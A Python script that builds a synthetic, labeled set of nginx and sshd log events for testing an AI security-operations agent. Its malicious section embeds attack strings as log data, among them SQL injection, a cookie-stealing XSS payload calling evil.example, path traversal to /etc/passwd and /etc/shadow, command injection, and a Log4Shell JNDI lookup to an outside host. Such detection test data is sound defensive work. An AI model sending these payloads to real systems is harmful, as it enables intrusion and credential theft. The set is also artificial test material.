"""
Generate a labeled test set of security events for the AI SOC agent.

Each event is one or more raw log lines from either an nginx web server
(access log, combined format) or sshd (auth.log), plus a ground-truth label:

    benign      normal activity, no action needed
    suspicious  worth a look, but not clearly an attack (recon, scanners)
    malicious   a real attack attempt or a confirmed compromise

The generator is deterministic (fixed seed) so results are reproducible.
Later you can replace or extend this with real logs from your lab VM.

Usage:
    python data/generate_dataset.py            # writes data/events.jsonl
"""

import json
import random
from datetime import datetime, timedelta
from pathlib import Path

rng = random.Random(42)
BASE_TIME = datetime(2026, 11, 25, 8, 0, 0)

INTERNAL_IPS = ["10.0.0.5", "10.0.0.12", "10.0.0.23", "192.168.1.40"]
CUSTOMER_IPS = ["84.241.12.7", "145.53.20.110", "77.161.3.88", "62.45.190.14",
                "31.21.104.56", "213.127.66.2", "95.97.140.31", "178.84.10.19"]
ATTACKER_IPS = ["185.220.101.34", "45.146.164.110", "193.42.33.7",
                "141.98.10.63", "103.75.201.4", "5.188.206.18"]

BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
]

_clock = {"t": BASE_TIME}


def tick(seconds_min=1, seconds_max=90):
    _clock["t"] += timedelta(seconds=rng.randint(seconds_min, seconds_max))
    return _clock["t"]


def nginx(ip, method, path, status, size, ua, referer="-"):
    ts = tick().strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "{referer}" "{ua}"'


def sshd(msg, host="web01"):
    t = tick(1, 5)
    pid = rng.randint(2000, 9000)
    return f"{t.strftime('%b %d %H:%M:%S')} {host} sshd[{pid}]: {msg}"


events = []


def add(source, lines, label, category):
    events.append({
        "id": f"evt-{len(events) + 1:03d}",
        "source": source,
        "lines": lines if isinstance(lines, list) else [lines],
        "label": label,
        "category": category,
    })


# ---------------------------------------------------------------- benign web
benign_paths = ["/", "/products", "/products/42", "/about", "/contact",
                "/blog/securing-your-home-network", "/cart", "/login",
                "/static/css/main.css", "/static/js/app.js", "/favicon.ico",
                "/search?q=wireless+headphones", "/products?page=2&sort=price"]
for _ in range(30):
    ip = rng.choice(CUSTOMER_IPS)
    path = rng.choice(benign_paths)
    add("nginx", nginx(ip, "GET", path, 200, rng.randint(512, 48000),
                       rng.choice(BROWSER_UAS)), "benign", "normal_browsing")

for _ in range(4):
    add("nginx", nginx(rng.choice(CUSTOMER_IPS), "POST", "/login", 302, 154,
                       rng.choice(BROWSER_UAS), "https://shop.example.com/login"),
        "benign", "normal_login")

add("nginx", nginx("66.249.66.1", "GET", "/robots.txt", 200, 68,
                   "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
    "benign", "search_crawler")
add("nginx", nginx("66.249.66.1", "GET", "/products/42", 200, 20311,
                   "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
    "benign", "search_crawler")
add("nginx", nginx(rng.choice(CUSTOMER_IPS), "GET", "/products/9999", 404, 162,
                   rng.choice(BROWSER_UAS)), "benign", "broken_link")
add("nginx", nginx("10.0.0.5", "GET", "/healthz", 200, 2,
                   "kube-probe/1.31"), "benign", "health_check")

# -------------------------------------------------------------- benign ssh
for user, ip in [("nicolas", "10.0.0.5"), ("deploy", "10.0.0.12"),
                 ("nicolas", "192.168.1.40"), ("backup", "10.0.0.23")]:
    add("sshd", sshd(f"Accepted publickey for {user} from {ip} port "
                     f"{rng.randint(40000, 65000)} ssh2: ED25519 SHA256:k3Yq9vTn2"),
        "benign", "normal_ssh_login")

add("sshd", [
    sshd("Failed password for nicolas from 10.0.0.5 port 51122 ssh2"),
    sshd("Accepted password for nicolas from 10.0.0.5 port 51122 ssh2"),
], "benign", "typo_then_success")
add("sshd", sshd("Disconnected from user deploy 10.0.0.12 port 50311"),
    "benign", "normal_disconnect")

# ---------------------------------------------------------- suspicious web
for ua in ["Nikto/2.5.0", "Mozilla/5.0 zgrab/0.x", "masscan/1.3"]:
    add("nginx", nginx(rng.choice(ATTACKER_IPS), "GET", "/", 200, 5120, ua),
        "suspicious", "scanner_fingerprint")
for path in ["/admin", "/phpmyadmin/", "/.git/config", "/wp-admin/", "/server-status"]:
    add("nginx", nginx(rng.choice(ATTACKER_IPS), "GET", path, 404, 162,
                       rng.choice(BROWSER_UAS)), "suspicious", "recon_probe")

# ---------------------------------------------------------- suspicious ssh
for user in ["admin", "oracle", "test"]:
    add("sshd", sshd(f"Failed password for invalid user {user} from "
                     f"{rng.choice(ATTACKER_IPS)} port {rng.randint(30000, 65000)} ssh2"),
        "suspicious", "single_invalid_user")
add("sshd", sshd(f"Connection closed by authenticating user root "
                 f"{rng.choice(ATTACKER_IPS)} port 44120 [preauth]"),
    "suspicious", "root_preauth")

# ----------------------------------------------------------- malicious web
attacks = [
    ("GET", "/products?id=1%27%20OR%20%271%27=%271", 200, "sql_injection"),
    ("GET", "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", 500, "sql_injection"),
    ("GET", "/search?q=%3Cscript%3Edocument.location=%27http://evil.example/c?%27%2Bdocument.cookie%3C/script%3E", 200, "xss"),
    ("GET", "/download?file=../../../../etc/passwd", 200, "path_traversal"),
    ("GET", "/static/..%2f..%2f..%2f..%2fetc/shadow", 403, "path_traversal"),
    ("GET", "/ping?host=127.0.0.1;cat%20/etc/passwd", 200, "command_injection"),
    ("GET", "/.env", 200, "secret_exposure"),
    ("POST", "/upload.php?cmd=whoami", 200, "webshell"),
]
for method, path, status, cat in attacks:
    add("nginx", nginx(rng.choice(ATTACKER_IPS), method, path, status,
                       rng.randint(100, 9000), rng.choice(BROWSER_UAS)),
        "malicious", cat)

add("nginx", nginx(rng.choice(ATTACKER_IPS), "GET", "/", 200, 5120,
                   "${jndi:ldap://45.146.164.110:1389/Exploit}"),
    "malicious", "log4shell")
add("nginx", nginx(rng.choice(ATTACKER_IPS), "GET", "/products?id=1", 200, 4410,
                   "sqlmap/1.8.11#stable (https://sqlmap.org)"),
    "malicious", "sqlmap")

attacker = rng.choice(ATTACKER_IPS)
add("nginx", [nginx(attacker, "POST", "/login", 401, 154,
                    "python-requests/2.32.3") for _ in range(8)],
    "malicious", "web_brute_force")

# ----------------------------------------------------------- malicious ssh
attacker = rng.choice(ATTACKER_IPS)
add("sshd", [sshd(f"Failed password for root from {attacker} port "
                  f"{rng.randint(30000, 65000)} ssh2") for _ in range(10)],
    "malicious", "ssh_brute_force")

attacker = rng.choice(ATTACKER_IPS)
add("sshd", [sshd(f"Failed password for invalid user {u} from {attacker} port "
                  f"{rng.randint(30000, 65000)} ssh2")
             for u in ["admin", "ubuntu", "pi", "user", "git", "postgres", "ftpuser"]],
    "malicious", "ssh_user_enumeration")

attacker = rng.choice(ATTACKER_IPS)
add("sshd",
    [sshd(f"Failed password for deploy from {attacker} port {rng.randint(30000, 65000)} ssh2")
     for _ in range(6)]
    + [sshd(f"Accepted password for deploy from {attacker} port 48211 ssh2")],
    "malicious", "ssh_brute_force_success")

add("sshd", sshd(f"Accepted password for root from {rng.choice(ATTACKER_IPS)} port 53001 ssh2"),
    "malicious", "external_root_login")

# ------------------------------------------------------------------- write
rng.shuffle(events)
for i, e in enumerate(events, 1):
    e["id"] = f"evt-{i:03d}"

out = Path(__file__).parent / "events.jsonl"
with out.open("w") as f:
    for e in events:
        f.write(json.dumps(e) + "\n")

counts = {}
for e in events:
    counts[e["label"]] = counts.get(e["label"], 0) + 1
print(f"Wrote {len(events)} events to {out}")
for label in ("benign", "suspicious", "malicious"):
    print(f"  {label:<11} {counts.get(label, 0)}")
